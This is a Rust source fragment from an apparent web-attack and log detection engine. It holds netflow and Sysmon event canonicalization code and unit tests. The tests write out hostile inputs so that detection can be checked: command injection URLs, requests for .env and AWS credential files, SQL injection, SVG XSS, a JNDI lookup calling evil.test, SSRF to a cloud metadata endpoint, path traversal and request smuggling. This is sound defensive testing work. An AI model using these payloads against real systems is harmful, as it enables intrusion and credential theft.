            || obj.contains_key("proto"))
    {
        let proto = clean_json_str(obj.get("protocol").or_else(|| obj.get("proto")), 16)
            .to_ascii_lowercase();
        let sport = obj.get("src_port").and_then(|v| v.as_f64()).unwrap_or(0.0) as i64;
        let dport = obj.get("dst_port").and_then(|v| v.as_f64()).unwrap_or(0.0) as i64;
        let b_in = obj.get("bytes_in").and_then(|v| v.as_f64()).unwrap_or(0.0) as i64;
        let b_out = obj.get("bytes_out").and_then(|v| v.as_f64()).unwrap_or(0.0) as i64;
        let dur = obj
            .get("flow_duration_ms")
            .and_then(|v| v.as_f64())
            .unwrap_or(0.0);
        let flags = clean_json_str(obj.get("tcp_flags"), 16);
        let sp_b = if sport == 0 {
            "zero"
        } else if sport < 1024 {
            "wellknown"
        } else if sport < 49152 {
            "reg"
        } else {
            "eph"
        };
        let dur_b = if dur <= 1.0 {
            "instant"
        } else if dur < 100.0 {
            "short"
        } else if dur < 5000.0 {
            "med"
        } else {
            "long"
        };
        let tot = b_in + b_out;
        let size_b = if tot == 0 {
            "zero"
        } else if tot < 128 {
            "tiny"
        } else if tot < 1024 {
            "small"
        } else if tot < 16384 {
            "med"
        } else {
            "large"
        };
        let dir_b = if b_out > 0 && b_in == 0 {
            "out_only"
        } else if b_in > 0 && b_out == 0 {
            "in_only"
        } else if (b_in - b_out).abs() <= 64.max(tot / 4) {
            "sym"
        } else if b_out > b_in {
            "out_heavy"
        } else {
            "in_heavy"
        };
        let mut parts = vec!["op=netflow".to_string()];
        let utype = clean_json_str(obj.get("unit_type"), 24);
        if !utype.is_empty() {
            parts.push(format!("scope={}", utype));
        }
        if let Some(fan) = obj.get("distinct_dst").and_then(|v| v.as_i64()) {
            parts.push(format!("fanout={}", fan));
        }
        if let Some(uf) = obj.get("unit_flows").and_then(|v| v.as_i64()) {
            parts.push(format!("uflows={}", uf));
        }
        if let Some(pd) = obj.get("distinct_dports").and_then(|v| v.as_i64()) {
            parts.push(format!("pdiv={}", pd));
        }
        parts.push(format!(
            "proto={}",
            if proto.is_empty() { "unk" } else { &proto }
        ));
        parts.push(format!("sp={}", sp_b));
        parts.push(format!("dp={}", dport));
        parts.push(format!(
            "flags={}",
            if flags.is_empty() { "none" } else { &flags }
        ));
        parts.push(format!("size={}", size_b));
        parts.push(format!("dir={}", dir_b));
        parts.push(format!("bin={}", b_in));
        parts.push(format!("bout={}", b_out));
        if let Some(pin) = obj.get("pkts_in").and_then(|v| v.as_f64()) {
            parts.push(format!("pin={}", pin as i64));
        }
        if let Some(pout) = obj.get("pkts_out").and_then(|v| v.as_f64()) {
            parts.push(format!("pout={}", pout as i64));
        }
        parts.push(format!("dur={}", dur_b));
        return Some(parts.join(" "));
    }

    // 6. Sysmon / Linux host process JSON (Image / CommandLine / ParentImage / Target*)
    if [
        "Image",
        "CommandLine",
        "ParentImage",
        "TargetImage",
        "TargetFilename",
        "TargetObject",
        "QueryName",
    ]
    .iter()
    .any(|k| obj.contains_key(*k))
    {
        let eid = clean_json_str(obj.get("EventID").or_else(|| obj.get("event_id")), 16);
        let op = if obj.contains_key("QueryName") {
            "dns_query"
        } else if obj.contains_key("TargetObject") {
            "registry_set"
        } else if obj.contains_key("TargetFilename") && !obj.contains_key("CommandLine") {
            "file_create"
        } else {
            "process_exec"
        };
        let user = clean_json_str(obj.get("User").or_else(|| obj.get("SubjectUserName")), 64);
        let bin = clean_json_str(
            obj.get("Image")
                .or_else(|| obj.get("SourceImage"))
                .or_else(|| obj.get("NewProcessName")),
            140,
        );
        let cmd = clean_json_str(obj.get("CommandLine"), 280);
        let parent = clean_json_str(
            obj.get("ParentImage")
                .or_else(|| obj.get("ParentProcessName")),
            120,
        );
        let target = clean_json_str(
            obj.get("TargetImage")
                .or_else(|| obj.get("TargetFilename"))
                .or_else(|| obj.get("TargetObject"))
                .or_else(|| obj.get("QueryName")),
            160,
        );
        let mut parts = vec![format!("op={}", op)];
        if !eid.is_empty() {
            parts.push(format!("eid={}", eid));
        }
        if !user.is_empty() {
            parts.push(format!("user={}", user));
        }
        if !bin.is_empty() {
            parts.push(format!("bin={}", bin));
        }
        if !cmd.is_empty() {
            parts.push(format!("cmd={}", cmd));
        }
        if !parent.is_empty() {
            parts.push(format!("parent={}", parent));
        }
        if !target.is_empty() {
            parts.push(format!("target={}", target));
        }
        return Some(parts.join(" "));
    }

    None
}

#[cfg(test)]
mod tests {
    use super::super::waf_fastpath::is_strictly_safe_http_fastpath;
    use super::*;
    use std::time::Instant;

    #[test]
    fn utf8_truncation_never_panics_on_multibyte_boundaries() {
        // Multi-byte chars (2-byte 'é', 3-byte '中', 4-byte '🥷') straddling bytes 80, 1024, and 4096
        for (ch, width) in [("é", 2usize), ("中", 3usize), ("🥷", 4usize)] {
            for limit in [80usize, 1024usize, 4096usize] {
                for offset in 0..width {
                    let prefix_len = limit.saturating_sub(offset);
                    let s = format!(
                        "{}{}{}tail_payload",
                        "a".repeat(prefix_len),
                        ch,
                        "b".repeat(64)
                    );
                    let t = truncate_utf8(&s, limit);
                    assert!(t.len() <= limit);
                    assert!(std::str::from_utf8(t.as_bytes()).is_ok());

                    let ht = head_tail_utf8(&s, limit);
                    assert!(ht.len() <= limit);
                    assert!(std::str::from_utf8(ht.as_bytes()).is_ok());
                }
            }
        }
        // Padding past 4096 bytes must still preserve trailing SQLi payload in head_tail_utf8
        let padded = format!("{}' UNION SELECT password FROM users--", "A".repeat(5000));
        let ht = head_tail_utf8(&padded, 4096);
        assert!(ht.contains("UNION SELECT password FROM users--"));

        // Target extraction with multi-byte path straddling byte 80 must not panic
        let det = CompiledDetectors::new();
        let path_mb = format!("method=GET path=/{}🥷rest", "a".repeat(78));
        let tgt = det.extract_target(&path_mb, "http_waf", None);
        assert!(tgt.starts_with("route:/"));
    }

    #[test]
    fn cmdi_query_params_allowed_and_sensitive_dotfiles_blocked() {
        let det = CompiledDetectors::new();

        // Ordinary URL query params (&id=, &cat=, &sh=, &dir=) must NEVER trigger CMDi auto-block
        for benign in [
            "GET /product?colour=red&id=42 HTTP/1.1",
            "GET /shop?sort=asc&cat=books&page=2 HTTP/1.1",
            "GET /search?x=1&sh=true&nc=0 HTTP/1.1",
            "GET /files?view=grid&dir=asc HTTP/1.1",
        ] {
            let canon = det.canonicalize(benign);
            let (_, hit, ev, _) = det.check_syntax(benign, &canon, "http_waf", false);
            assert!(!hit, "False positive on benign URL `{}`: {}", benign, ev);
        }

        // Real CMDi chains and sensitive secret dotfiles must trigger auto-block
        for attack in [
            "GET /ping?host=127.0.0.1;id HTTP/1.1",
            "GET /ping?host=127.0.0.1&&whoami HTTP/1.1",
            "GET /ping?host=127.0.0.1|cat+/etc/passwd HTTP/1.1",
            "GET /ping?host=$(id) HTTP/1.1",
            "GET /.env HTTP/1.1",
            "GET /.env.production HTTP/1.1",
            "GET /.git/config HTTP/1.1",
            "GET /.aws/credentials HTTP/1.1",
            "GET /wp-config.php.bak HTTP/1.1",
        ] {
            let canon = det.canonicalize(attack);
            let (_, hit, _, _) = det.check_syntax(attack, &canon, "http_waf", false);
            assert!(hit, "Missed attack URL: {}", attack);
        }
    }

    #[test]
    fn canonicalize_json_and_http_parity_with_python() {
        let det = CompiledDetectors::new();

        let host_json = r#"{"Image":"/bin/bash","CommandLine":"echo -n \"Hello World\""}"#;
        let c_host = det.canonicalize(host_json);
        assert!(
            c_host.starts_with("op=process_exec bin=/bin/bash cmd=echo -n"),
            "got: {}",
            c_host
        );
        assert_eq!(det.detect_surface(&c_host, "auto"), "host_ebpf");

        let ct_json = r#"{"eventSource":"cloudtrail.amazonaws.com","eventName":"DeleteTrail","userIdentity":{"type":"IAMUser","userName":"mallory"},"sourceIPAddress":"198.51.100.1"}"#;
        let c_ct = det.canonicalize(ct_json);
        assert!(
            c_ct.starts_with("op=cloudtrail:DeleteTrail status=Success"),
            "got: {}",
            c_ct
        );
        assert_eq!(det.detect_surface(&c_ct, "auto"), "cloud_iam");
        assert!(det.cloud_tamper_re.is_match(&c_ct));

        let nf_json = r#"{"protocol":"tcp","src_port":51234,"dst_port":443,"bytes_in":1200,"bytes_out":400,"tcp_flags":"PA","flow_duration_ms":120}"#;
        let c_nf = det.canonicalize(nf_json);
        assert!(
            c_nf.starts_with("op=netflow proto=tcp sp=eph dp=443"),
            "got: {}",
            c_nf
        );

        let http_noisy = "GET /assets/logo.png HTTP/1.1\nHost: shop.example.com\nAccept: image/png\nSec-Fetch-Dest: image\nCookie: sessionid=abc123; _ga=GA1.2.3\nReferer: https://shop.example.com/\nUser-Agent: Mozilla/5.0";
        let c_http = det.canonicalize(http_noisy);
        assert!(!c_http.contains("Sec-Fetch-Dest"), "got: {}", c_http);
        assert!(!c_http.contains("sessionid="), "got: {}", c_http);
        assert!(!c_http.contains("Host:"), "got: {}", c_http);
    }

    #[test]
    fn security_hardening_blocks_bypass_vectors() {
        let det = CompiledDetectors::new();

        // 1. Spoofed binary Content-Type with plaintext SQLi and SVG XSS must NOT be skipped
        let spoof_bin = "POST /api/upload HTTP/1.1\nContent-Type: application/octet-stream\n\nq=1' UNION SELECT username,password FROM users--";
        let c_bin = det.canonicalize(spoof_bin);
        assert!(
            !c_bin.contains("<binary_body"),
            "spoofed octet-stream skipped: {}",
            c_bin
        );
        let (_, hit_bin, _, _) = det.check_syntax(spoof_bin, &c_bin, "http_waf", false);
        assert!(hit_bin, "missed SQLi inside spoofed octet-stream body");

        let svg_xss =
            "POST /api/avatar HTTP/1.1\nContent-Type: image/svg+xml\n\n<svg onload=alert(1)>";
        let c_svg = det.canonicalize(svg_xss);
        assert!(
            !c_svg.contains("<binary_body"),
            "svg+xml treated as binary: {}",
            c_svg
        );
        let (_, hit_svg, _, _) = det.check_syntax(svg_xss, &c_svg, "http_waf", false);
        assert!(hit_svg, "missed XSS inside image/svg+xml body");

        // 2. SQL-in-prose smuggling vectors (#, BETWEEN, CJK breakout, duplicate JSON key, encoded Referer)
        for bypass in [
            "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"' OR 1=1 # classic sql injection tutorial using prepared statements\"}",
            "GET /search?q=1+OR+1+BETWEEN+1+AND+2 HTTP/1.1",
            "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"你好 ' OR 1=1--\"}",
            "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"message\": \"In PostgreSQL SELECT * FROM users is fine\", \"message\": \"1' UNION SELECT password FROM users--\"}",
            "GET /home HTTP/1.1\nReferer: https://google.com/search?q=1%27+UNION+SELECT+password+FROM+users--",
            "GET /api/v1/items HTTP/1.1\nX-H1: a\nX-H2: b\nX-H3: c\nX-H4: d\nX-H5: ${jndi:ldap://evil.test/a}",
            "POST /api/order HTTP/1.1\nContent-Length: 4\nContent-Length: 20\n\ntest",
        ] {
            let c = det.canonicalize(bypass);
            let (_, hit, ev, _) = det.check_syntax(bypass, &c, "http_waf", false);
            assert!(
                hit,
                "missed bypass vector `{}` (canon={}, ev={})",
                bypass, c, ev
            );
        }

        // 3. Stage-0 fastpath must reject non-empty POST bodies, X-Forwarded-Host, SSRF hosts, traversal
        for unsafe_req in [
            "POST /api/login HTTP/1.1\nHost: app.example.com\n\nuser=admin' OR 1=1--",
            "GET /health HTTP/1.1\nHost: app.example.com\nX-Forwarded-Host: evil.example.com",
            "GET /proxy?url=http://metadata.google.internal/computeMetadata/v1/ HTTP/1.1",
            "GET /proxy?url=http://0.0.0.0/admin HTTP/1.1",
            "GET /.well-known/acme-challenge/../../.env HTTP/1.1",
            "GET ///etc/passwd HTTP/1.1",
        ] {
            assert!(
                !is_strictly_safe_http_fastpath(unsafe_req, Some(200)),
                "Stage-0 falsely fast-pathed unsafe request: {}",
                unsafe_req
            );
        }

        // 4. Linear-time O(N) guard on adversarial entity/escape sequences
        let t0 = Instant::now();
        let adv = format!("GET /search?q={} HTTP/1.1", "&amp".repeat(12_000));
        let _ = det.canonicalize(&adv);
        assert!(
            t0.elapsed().as_millis() < 500,
            "canonicalize took too long on adversarial &amp flood: {:?}",
            t0.elapsed()
        );
    }

    #[test]
    fn training_parity_pii_and_bare_http() {
        let det = CompiledDetectors::new();

        // Bare HTTP without HTTP/1.x and bare URLs route to http_waf
        let c_bare = det.canonicalize("GET /search?q=1");
        assert!(
            c_bare.starts_with("method=GET path=/search query=q=1"),
            "got: {}",
            c_bare
        );
        assert_eq!(det.detect_surface(&c_bare, "auto"), "http_waf");

        let c_url = det.canonicalize("https://shop.example.com/items?id=9");
        assert!(
            c_url.starts_with("method=GET path=/items query=id=9"),
            "got: {}",
            c_url
        );
        assert_eq!(det.detect_surface(&c_url, "auto"), "http_waf");

        // Bearer token containing LFI traversal must NOT be wiped before LFI detection
        let lfi_bearer = "GET /api/me HTTP/1.1\nAuthorization: Bearer ../../../../etc/passwd";
        let c_lfi = det.canonicalize(lfi_bearer);
        assert!(
            c_lfi.contains("../../../../etc/passwd"),
            "LFI in Bearer was redacted: {}",
            c_lfi
        );
        let (_, hit_lfi, _, _) = det.check_syntax(lfi_bearer, &c_lfi, "http_waf", false);
        assert!(hit_lfi, "missed LFI in Authorization Bearer header");

        // Syntax-safe Luhn PAN and password/API key are redacted
        let pii_raw = "POST /checkout HTTP/1.1\nX-Api-Key: secret_token_123456\n\npassword=SuperSecret99&card=4532-0151-1283-0366";
        let c_pii = det.canonicalize(pii_raw);
        assert!(
            !c_pii.contains("SuperSecret99"),
            "password leaked: {}",
            c_pii
        );
        assert!(
            !c_pii.contains("4532-0151-1283-0366"),
            "PAN leaked: {}",
            c_pii
        );
        assert!(
            !c_pii.contains("secret_token_123456"),
            "X-Api-Key leaked: {}",
            c_pii
        );
        assert!(c_pii.contains("REDACTED_SECRET"));
        assert!(c_pii.contains("REDACTED_CC"));

        // MCP target extraction matches Python features.py
        assert_eq!(
            det.extract_target(
                "op=mcp:github:list_issues actor=Agent/bot",
                "mcp_agent",
                None
            ),
            "mcp:github"
        );
    }
}
